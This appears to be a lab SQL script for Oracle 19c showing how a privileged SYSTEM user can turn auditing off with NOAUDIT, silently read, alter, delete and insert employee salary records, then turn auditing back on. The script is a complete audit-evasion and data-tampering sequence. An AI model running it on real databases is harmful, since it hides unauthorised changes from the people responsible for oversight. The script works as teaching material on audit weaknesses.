-- attack on Oracle 19c (traditional auditing, AUDIT_TRAIL=DB,EXTENDED). Run as SYSTEM in the PDB.
AUDIT SELECT, INSERT, UPDATE, DELETE ON system.nhanvien BY ACCESS;

-- audit ON: logged operations
SELECT * FROM system.nhanvien WHERE id_nhanvien = 10;
INSERT INTO system.nhanvien VALUES (11,'Quy','Doan Ngoc','0987651234',TO_DATE('03-02-1991','DD-MM-YYYY'),11000000);
UPDATE system.nhanvien SET luong = 11500000 WHERE id_nhanvien = 11;
DELETE FROM system.nhanvien WHERE id_nhanvien = 11;
COMMIT;

-- audit OFF: the attack
NOAUDIT SELECT, INSERT, UPDATE, DELETE ON system.nhanvien;
SELECT * FROM system.nhanvien WHERE luong > 12000000;
UPDATE system.nhanvien SET luong = 14000000 WHERE id_nhanvien = 9;
DELETE system.nhanvien WHERE id_nhanvien = 5;
INSERT INTO system.nhanvien VALUES (12,'Mal','Ice','0900000000',TO_DATE('01-01-2000','DD-MM-YYYY'),99000000);
COMMIT;
AUDIT SELECT, INSERT, UPDATE, DELETE ON system.nhanvien BY ACCESS;
EXIT